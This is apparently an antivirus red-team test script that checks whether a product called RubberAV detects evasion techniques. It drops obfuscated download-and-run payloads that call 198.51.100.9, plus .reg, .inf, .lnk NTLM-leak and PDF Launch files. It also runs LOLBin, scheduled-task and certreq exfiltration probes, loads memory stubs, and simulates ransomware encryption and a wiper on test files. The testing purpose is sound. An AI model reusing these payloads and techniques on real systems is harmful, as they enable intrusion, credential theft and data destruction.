<#
.SYNOPSIS
    Wave 7 Advanced General-Class Red-Team Battery — probes 18 hard structural bypasses:
    Chr()/format obfuscation, .reg/.inf drops, RX-only packed PE, fetch(data:) HTML smuggling,
    .lnk NTLM IconLocation leak, dropzone rundll32/regsvr32, certutil -decodehex, Register-ScheduledTask,
    sRDI offset-PE, rename-first random-extension ransomware, and 0-byte truncation wiper.
#>
param(
    [string]$InstallerPath = 'C:\RubberTest\RubberAV-1.4.0-Setup.exe',
    [string]$ReportPath = 'C:\RubberTest\wave7_report.json',
    [string]$TestUser = 'RubberAV'
)

$ErrorActionPreference = 'Continue'
$RubberExe = 'C:\Program Files\RubberAV\rubber.exe'
$StatusFile = 'C:\ProgramData\RubberAV-Status\status.txt'
$DownloadsDir = "C:\Users\$TestUser\Downloads"
$DocsBase = "C:\Users\$TestUser\Documents"

function Read-SvcStatus {
    $map = @{}
    if (Test-Path $StatusFile) {
        foreach ($line in (Get-Content $StatusFile -ErrorAction SilentlyContinue)) {
            $kv = $line -split '=', 2
            if ($kv.Count -eq 2) { $map[$kv[0].Trim()] = $kv[1].Trim() }
        }
    }
    return $map
}

function Get-Sha256($p) {
    if (Test-Path $p) { return (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() }
    return ''
}

function Wait-ForHeartbeat {
    param([int]$MaxWaitMs = 4500)
    $prevTs = (Read-SvcStatus)['updated_at']
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.ElapsedMilliseconds -lt $MaxWaitMs) {
        Start-Sleep -Milliseconds 350
        $cur = Read-SvcStatus
        if ($cur['updated_at'] -and $cur['updated_at'] -ne $prevTs) { return $cur }
    }
    return (Read-SvcStatus)
}

$instProc = Start-Process -FilePath $InstallerPath -ArgumentList '/VERYSILENT','/NORESTART','/SUPPRESSMSGBOXES' -Wait -PassThru
Start-Sleep -Seconds 5
$svc = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
if (-not $svc -or $svc.Status -ne 'Running') { throw "RubberAV service not running after install" }

$report = [ordered]@{
    timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
    tier1e_drops = @()
    tier2e_behavior = @()
    tier3e_memory = @()
    tier4e_ransomware = @()
}

Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem

# ============================================================================
# TIER 1E: 8 Advanced Static/Format/Obfuscation Bypasses
# ============================================================================
New-Item -Path $DownloadsDir -ItemType Directory -Force | Out-Null
$rtDir = Join-Path $DownloadsDir 'Wave7RtTest'
Remove-Item -Path $rtDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $rtDir -ItemType Directory -Force | Out-Null

function Test-Drop {
    param([string]$Name, [byte[]]$Bytes = $null, [scriptblock]$CustomCreator = $null)
    $target = Join-Path $rtDir $Name
    $t0 = [Diagnostics.Stopwatch]::StartNew()
    if ($CustomCreator) { & $CustomCreator $target }
    else { [IO.File]::WriteAllBytes($target, $Bytes) }
    $quarantined = $false
    while ($t0.ElapsedMilliseconds -lt 3200) {
        if (-not (Test-Path $target)) { $quarantined = $true; break }
        Start-Sleep -Milliseconds 80
    }
    $t0.Stop()
    $fbSev = 'QUARANTINED'; $fbScore = 0; $fbRules = @()
    if (-not $quarantined -and (Test-Path $target)) {
        $raw = & $RubberExe scan $target --no-cache --no-verify --json --all 2>$null | Select-Object -First 1
        if ($raw) {
            try {
                $j = $raw | ConvertFrom-Json
                $fbSev = $j.severity; $fbScore = $j.score
                $fbRules = @($j.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        Remove-Item -LiteralPath $target -Force -ErrorAction SilentlyContinue
    }
    return [ordered]@{
        name = $Name; auto_quarantined = $quarantined; latency_ms = [int]$t0.ElapsedMilliseconds
        fallback_severity = $fbSev; fallback_score = $fbScore; fallback_rules = $fbRules
    }
}

# w7_01: VBScript Chr() + & concat obfuscation hiding WScript.Shell + powershell download cradle
$vbsChr = 'Dim o: Set o = CreateObject(Chr(87)&Chr(83)&Chr(99)&Chr(114)&Chr(105)&Chr(112)&Chr(116)&Chr(46)&Chr(83)&Chr(104)&Chr(101)&Chr(108)&Chr(108)): o.Run Chr(112)&Chr(111)&Chr(119)&Chr(101)&Chr(114)&Chr(115)&Chr(104)&Chr(101)&Chr(108)&Chr(108)&" -c " & Chr(34) & Chr(105)&Chr(114)&Chr(109)&Chr(32)&Chr(104)&Chr(116)&Chr(116)&Chr(112)&"://198.51.100.9/v | "&Chr(105)&Chr(101)&Chr(120)&Chr(34), 0, False'
$report.tier1e_drops += Test-Drop 'w7_01_vbs_chr_concat.vbs' ([Text.Encoding]::ASCII.GetBytes($vbsChr))

# w7_02: Pure PowerShell -f format-string reordering (no stealth flags, no [char], no backticks)
$psFmt = '&("{1}{0}" -f ''ex'',''i'') ((New-Object ("{1}{0}{2}" -f ''Web'',''Net.'',''Client'')).("{2}{0}{1}" -f ''load'',''String'',''Down'').Invoke(("{0}{1}198.51.100.9/f" -f ''http'',''://'')))'
$report.tier1e_drops += Test-Drop 'w7_02_ps_format_obf.ps1' ([Text.Encoding]::UTF8.GetBytes($psFmt))

# w7_03: UTF-16LE Windows Registry (.reg) persistence dropper
$regTxt = "Windows Registry Editor Version 5.00`r`n`r`n[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]`r`n`"SysUpd`"=`"powershell.exe -nop -w hidden -ep bypass -c \`"irm http://198.51.100.9/r | iex\`"`"`r`n"
$regU16 = [byte[]]@(0xFF, 0xFE) + [Text.Encoding]::Unicode.GetBytes($regTxt)
$report.tier1e_drops += Test-Drop 'w7_03_persist.reg' $regU16

# w7_04: Weaponized CMSTP / SetupAPI .inf execution payload
$infTxt = "[version]`r`nSignature=`$chicago`$`r`nAdvancedINF=2.5`r`n[DefaultInstall]`r`nRunPreSetupCommands=RunCmd`r`n[RunCmd]`r`npowershell.exe -nop -w hidden -ep bypass -c `"irm http://198.51.100.9/inf | iex`"`r`n"
$report.tier1e_drops += Test-Drop 'w7_04_cmstp.inf' ([Text.Encoding]::ASCII.GetBytes($infTxt))

# w7_05: Unsigned packed RX-only PE64 (no RWX!) with high-entropy .text + VirtualProtect/CreateThread/LoadLibraryA/GetProcAddress
$peRx = New-Object byte[] 16384
$peRx[0] = 0x4D; $peRx[1] = 0x5A; $peRx[0x3C] = 0x80
$peRx[0x80] = 0x50; $peRx[0x81] = 0x45; $peRx[0x84] = 0x64; $peRx[0x85] = 0x86
$peRx[0x86] = 2; $peRx[0x94] = 0xF0; $peRx[0x96] = 0x22
$peRx[0x98] = 0x0B; $peRx[0x99] = 0x02; $peRx[0xA8] = 0x00; $peRx[0xA9] = 0x10
$peRx[0xD0] = 0x00; $peRx[0xD1] = 0x30; $peRx[0xD4] = 0x00; $peRx[0xD5] = 0x04; $peRx[0x104] = 16
$peRx[0x110] = 0x00; $peRx[0x111] = 0x20; $peRx[0x114] = 0x40
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".text`0`0`0"), 0, $peRx, 0x188, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peRx, 0x190, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peRx, 0x194, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peRx, 0x198, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x0400), 0, $peRx, 0x19C, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x60000020), 0, $peRx, 0x1AC, 4) # RX only (not RWX)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".rdata`0`0"), 0, $peRx, 0x1B0, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peRx, 0x1B8, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2000), 0, $peRx, 0x1BC, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $peRx, 0x1C0, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1400), 0, $peRx, 0x1C4, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x40000040), 0, $peRx, 0x1D4, 4)
$rng7 = [Security.Cryptography.RandomNumberGenerator]::Create()
$randTxt = New-Object byte[] 4096; $rng7.GetBytes($randTxt)
[Array]::Copy($randTxt, 0, $peRx, 0x400, 4096)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $peRx, 0x1400, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2080), 0, $peRx, 0x140C, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $peRx, 0x1410, 4)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20A0), 0, $peRx, 0x1440, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20C0), 0, $peRx, 0x1448, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20E0), 0, $peRx, 0x1450, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x2100), 0, $peRx, 0x1458, 8)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("KERNEL32.dll`0"), 0, $peRx, 0x1480, 13)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0VirtualProtect`0"), 0, $peRx, 0x14A0, 17)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0CreateThread`0"), 0, $peRx, 0x14C0, 15)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0LoadLibraryA`0"), 0, $peRx, 0x14E0, 15)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0GetProcAddress`0"), 0, $peRx, 0x1500, 17)
$report.tier1e_drops += Test-Drop 'w7_05_packed_rx_loader.exe' $peRx

# w7_06: Modern HTML Smuggling via fetch("data:application/octet-stream;base64,...") (NO atob()!)
$fetchSmug = '<!doctype html><html><body><script>fetch("data:application/octet-stream;base64,TVqQAAMAAAAEAAAA//8A").then(r=>r.blob()).then(b=>{var a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="report.iso";a.click();});</script></body></html>'
$report.tier1e_drops += Test-Drop 'w7_06_fetch_data_smug.html' ([Text.Encoding]::UTF8.GetBytes($fetchSmug))

# w7_07: Zero-click NTLMv2 harvesting .lnk (benign TargetPath=notepad.exe, remote UNC IconLocation!)
$report.tier1e_drops += Test-Drop 'w7_07_ntlm_icon.lnk' -CustomCreator {
    param($dst)
    $wsh = New-Object -ComObject WScript.Shell
    $sc = $wsh.CreateShortcut($dst)
    $sc.TargetPath = 'C:\Windows\System32\notepad.exe'
    $sc.IconLocation = '\\198.51.100.9\share\invoice.ico,0'
    $sc.Save()
}

# w7_08: PDF with octal-escaped Launch/JavaScript strings
$pdfOct = "%PDF-1.7`n1 0 obj << /Type /Catalog /OpenAction << /S /Launch /Win << /F (\143\155\144\056\145\170\145) /P (/c \160\157\167\145\162\163\150\145\154\154 -w 1) >> >> >> endobj`n%%EOF`n"
$report.tier1e_drops += Test-Drop 'w7_08_pdf_octal_launch.pdf' ([Text.Encoding]::ASCII.GetBytes($pdfOct))

# ============================================================================
# TIER 2E: 6 New Live Behavioral, LOLBin & COM-API Persistence Probes
# ============================================================================
Start-Sleep -Seconds 4
$null = Wait-ForHeartbeat

function Measure-Beh([string]$Name, [scriptblock]$Action) {
    $before = [int64]((Read-SvcStatus)['behavior_alerts'])
    & $Action
    Start-Sleep -Milliseconds 3500
    $st = Wait-ForHeartbeat -MaxWaitMs 4500
    $after = [int64]($st['behavior_alerts'])
    return [ordered]@{ name = $Name; detected = (($after - $before) -gt 0); alerts_delta = ($after - $before) }
}

# 1. rundll32 loading DLL from user drop zone (C:\Users\Public\)
$report.tier2e_behavior += Measure-Beh 'w7_beh_01_rundll32_dropzone' {
    $rp = Start-Process -FilePath 'rundll32.exe' -ArgumentList 'C:\Users\Public\evil_drop.dll,DllRegisterServer' -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 1200
    if ($rp -and -not $rp.HasExited) { Stop-Process -Id $rp.Id -Force -ErrorAction SilentlyContinue }
}

# 2. regsvr32 /s loading DLL from user drop zone (C:\Users\Public\)
$report.tier2e_behavior += Measure-Beh 'w7_beh_02_regsvr32_dropzone' {
    $rp = Start-Process -FilePath 'regsvr32.exe' -ArgumentList '/s','C:\Users\Public\evil_reg.dll' -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 1200
    if ($rp -and -not $rp.HasExited) { Stop-Process -Id $rp.Id -Force -ErrorAction SilentlyContinue }
}

# 3. certutil -decodehex payload staging
$report.tier2e_behavior += Measure-Beh 'w7_beh_03_certutil_decodehex' {
    Start-Process -FilePath 'certutil.exe' -ArgumentList '-decodehex','C:\RubberTest\none.hex','C:\Windows\Temp\none.bin' -Wait -WindowStyle Hidden
}

# 4. Register-ScheduledTask via COM/CIM API (bypasses schtasks.exe completely!)
$report.tier2e_behavior += Measure-Beh 'w7_beh_04_ps_register_schedtask' {
    try {
        $act = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-NoP -W Hidden -c "irm http://198.51.100.9/t | iex"'
        Register-ScheduledTask -TaskName 'RubberComTaskTest' -Action $act -Force -ErrorAction Stop | Out-Null
        Start-Sleep -Milliseconds 1200
        Unregister-ScheduledTask -TaskName 'RubberComTaskTest' -Confirm:$false -ErrorAction SilentlyContinue
    } catch {}
}

# 5. PowerShell firewall-disable ScriptBlock (benign dead branch `if ($false)` triggers real ETW 4104!)
$report.tier2e_behavior += Measure-Beh 'w7_beh_05_ps_firewall_disable_4104' {
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-Command','if ($false) { Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False }; Write-Output ok' -Wait -WindowStyle Hidden
}

# 6. certreq -Post HTTP exfiltration LOLBin
$report.tier2e_behavior += Measure-Beh 'w7_beh_06_certreq_post_http' {
    $cp = Start-Process -FilePath 'certreq.exe' -ArgumentList '-Post','-config','http://198.51.100.9/','C:\Windows\win.ini' -PassThru -WindowStyle Hidden
    Start-Sleep -Milliseconds 1200
    if ($cp -and -not $cp.HasExited) { Stop-Process -Id $cp.Id -Force -ErrorAction SilentlyContinue }
}

# ============================================================================
# TIER 3E: 2 Live Memory Bypasses (sRDI Offset-PE + Indirect Syscall Stub)
# ============================================================================
$memCode7 = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public static class MemSim7 {
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtect(IntPtr a, UIntPtr sz, uint np, out uint op);

    public static void Main(string[] args) {
        string mode = args.Length > 0 ? args[0] : "srdi_offset_pe";
        if (mode == "srdi_offset_pe") {
            // Donut / sRDI style: 4 KiB bootstrap/NOP prefix followed by MZ+PE header at offset 0x1000!
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)65536, 0x3000, 0x40);
            if (p != IntPtr.Zero) {
                byte[] buf = new byte[8192];
                for (int i = 0; i < 4096; i++) buf[i] = 0x90;
                int b = 4096;
                buf[b + 0] = 0x4D; buf[b + 1] = 0x5A; buf[b + 0x3C] = 0x40;
                buf[b + 0x40] = 0x50; buf[b + 0x41] = 0x45;
                buf[b + 0x44] = 0x64; buf[b + 0x45] = 0x86; buf[b + 0x46] = 1; buf[b + 0x54] = 0xF0;
                buf[b + 0x58] = 0x0B; buf[b + 0x59] = 0x02;
                Marshal.Copy(buf, 0, p, buf.Length);
                Thread.Sleep(8000);
                VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        } else if (mode == "indirect_syscall") {
            // Indirect syscall stub: mov r10, rcx; mov eax, 0x18; jmp r11 (4C 8B D1 B8 18 00 00 00 41 FF E3)
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)4096, 0x3000, 0x04);
            if (p != IntPtr.Zero) {
                byte[] stub = new byte[] { 0x4C, 0x8B, 0xD1, 0xB8, 0x18, 0x00, 0x00, 0x00, 0x41, 0xFF, 0xE3 };
                Marshal.Copy(stub, 0, p, stub.Length);
                uint oldP; VirtualProtect(p, (UIntPtr)4096, 0x20, out oldP);
                Thread.Sleep(8000); VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        }
    }
}
'@
$mem7Exe = 'C:\RubberTest\memsim7.exe'
Remove-Item $mem7Exe -Force -ErrorAction SilentlyContinue
Add-Type -TypeDefinition $memCode7 -OutputAssembly $mem7Exe -OutputType ConsoleApplication -ErrorAction SilentlyContinue

foreach ($mode in @('srdi_offset_pe','indirect_syscall')) {
    $score = 0; $sev = 'CLEAN'; $rules = @()
    if (Test-Path $mem7Exe) {
        $mp = Start-Process -FilePath $mem7Exe -ArgumentList $mode -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 1000
        $mOut = & $RubberExe memscan --pid $mp.Id --json 2>$null | Select-Object -First 1
        if ($mOut) {
            try {
                $mj = $mOut | ConvertFrom-Json
                $score = $mj.score; $sev = $mj.severity
                $rules = @($mj.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        if (-not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
    }
    $report.tier3e_memory += [ordered]@{ mode = $mode; detected = ($score -gt 0); severity = $sev; score = $score; rules = $rules }
}
Remove-Item $mem7Exe -Force -ErrorAction SilentlyContinue

# ============================================================================
# TIER 4E: 2 Zero-Day Ransomware/Wiper Bypasses (Rename-First Random Ext + 0-Byte Truncate)
# ============================================================================
function Make-DocsSet([string]$Dir) {
    Remove-Item -Path $Dir -Recurse -Force -ErrorAction SilentlyContinue
    New-Item -Path $Dir -ItemType Directory -Force | Out-Null
    $hashes = @{}
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "doc_$i.txt"
        [IO.File]::WriteAllText($p, ("Clean financial audit ledger text line #$i.`r`n" * 40))
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "sheet_$i.docx"
        $ms = New-Object IO.MemoryStream
        $z = New-Object IO.Compression.ZipArchive($ms, [IO.Compression.ZipArchiveMode]::Create, $true)
        $e = $z.CreateEntry('word/document.xml'); $w = New-Object IO.StreamWriter($e.Open())
        $w.Write("<w:document><w:body><w:p><w:r><w:t>Audit Contract #$i</w:t></w:r></w:p></w:body></w:document>")
        $w.Dispose(); $z.Dispose()
        [IO.File]::WriteAllBytes($p, $ms.ToArray())
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "bill_$i.pdf"
        $pdf = "%PDF-1.4`n1 0 obj << /Type /Catalog >> endobj`n" + ("Clean statement row $i `n" * 60) + "%%EOF`n"
        [IO.File]::WriteAllBytes($p, [Text.Encoding]::ASCII.GetBytes($pdf))
        $hashes[$p] = Get-Sha256 $p
    }
    return $hashes
}

$rngRw = [Security.Cryptography.RandomNumberGenerator]::Create()
$encBuf = New-Object byte[] 4096

# 4E-1: Rename-FIRST to unseen random extension (.z9k3x1) THEN encrypt in-place!
$dirRen = Join-Path $DocsBase 'Wave7RwRenameFirst'
$hRen = Make-DocsSet $dirRen
Start-Sleep -Seconds 2 # Uses live enrollment without even restarting!
$rwB1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
foreach ($p in @($hRen.Keys)) {
    $dst = "$p.z9k3x1"
    Move-Item -LiteralPath $p -Destination $dst -Force -ErrorAction SilentlyContinue
    $rngRw.GetBytes($encBuf)
    [IO.File]::WriteAllBytes($dst, $encBuf)
}
Start-Sleep -Seconds 4
$rwA1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok1 = 0; $fail1 = @()
foreach ($kv in $hRen.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok1++ } else { $fail1 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4e_ransomware += [ordered]@{ scenario = 'w7_rw_01_rename_first_rand_ext'; total = $hRen.Count; restored = $ok1; alerts_delta = ($rwA1 - $rwB1); failed = $fail1 }

# 4E-2: Zero-byte truncation wiper (truncates 9 user docs to 0 bytes without deleting!)
$dirTr = Join-Path $DocsBase 'Wave7RwTruncate0'
$hTr = Make-DocsSet $dirTr
Start-Sleep -Seconds 2
$rwB2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
foreach ($p in @($hTr.Keys)) { [IO.File]::WriteAllBytes($p, [byte[]]@()) }
Start-Sleep -Seconds 4
$rwA2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok2 = 0; $fail2 = @()
foreach ($kv in $hTr.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok2++ } else { $fail2 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4e_ransomware += [ordered]@{ scenario = 'w7_rw_02_zero_byte_truncate_wiper'; total = $hTr.Count; restored = $ok2; alerts_delta = ($rwA2 - $rwB2); failed = $fail2 }

$report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
Write-Output "WAVE7_REPORT_WRITTEN=$ReportPath"
